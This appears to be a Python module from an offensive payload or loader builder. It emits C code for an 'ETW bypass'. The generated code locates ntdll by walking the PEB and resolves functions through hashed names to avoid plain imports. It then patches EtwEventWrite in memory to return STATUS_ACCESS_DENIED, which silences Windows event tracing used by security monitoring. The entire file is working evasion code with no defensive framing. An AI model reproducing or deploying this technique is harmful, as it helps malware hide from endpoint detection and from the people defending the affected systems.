class EtwBypass:
    def __init__(self, prefix="GC"):
        self.prefix = prefix
        self.name = "etw_bypass"
        self.description = "ETW Bypass patches EtwEventWrite to return STATUS_ACCESS_DENIED"

    def generate_header_declaration(self):
        return f"EXTERN_C BOOL {self.prefix}_PatchEtw(VOID);"

    def generate_helpers(self):
        p = self.prefix
        return f"""
static PVOID {p}_GetNtdllBase(VOID) {{
    #if defined(_WIN64)
    PPEB pPeb = (PPEB)__readgsqword(0x60);
    #else
    PPEB pPeb = (PPEB)__readfsdword(0x30);
    #endif

    if (!pPeb || !pPeb->Ldr) return NULL;

    PLIST_ENTRY pHead = &pPeb->Ldr->InMemoryOrderModuleList;
    PLIST_ENTRY pEntry = pHead->Flink;

    if (!pEntry || pEntry == pHead) return NULL;
    pEntry = pEntry->Flink;
    if (!pEntry || pEntry == pHead) return NULL;

    PLDR_DATA_TABLE_ENTRY pMod = CONTAINING_RECORD(pEntry, LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks);
    return pMod ? pMod->DllBase : NULL;
}}
"""

    def generate_implementation(self, hash_etw_event_write):
        p = self.prefix
        return f"""
BOOL {p}_PatchEtw(VOID) {{
    PVOID pNtdll = {p}_GetNtdllBase();
    if (!pNtdll) return FALSE;

    PVOID pTarget = {p}_GetProcByHash(pNtdll, 0x{hash_etw_event_write:08X}U);
    if (!pTarget) return FALSE;

    DWORD oldProt = 0;
    if (!VirtualProtect(pTarget, 16, PAGE_EXECUTE_READWRITE, &oldProt))
        return FALSE;

    PBYTE patch = (PBYTE)pTarget;
    patch[0] = 0xB8u;
    *(DWORD*)(patch + 1) = 0xC0000022u;
    patch[5] = 0xC3u;

    DWORD tmpProt = 0;
    VirtualProtect(pTarget, 16, oldProt, &tmpProt);

    typedef NTSTATUS (NTAPI *pfnNtFlushInstructionCache)(HANDLE, PVOID, SIZE_T);
    pfnNtFlushInstructionCache pFlush = (pfnNtFlushInstructionCache){p}_GetProcByHash(pNtdll, 0x{self._hash("NtFlushInstructionCache"):08X}U);
    if (pFlush) pFlush((HANDLE)-1, pTarget, 16);

    return TRUE;
}}
"""

    def _hash(self, name):
        h = 5381
        for c in name:
            h = ((h << 5) + h) + ord(c)
        return h & 0xFFFFFFFF
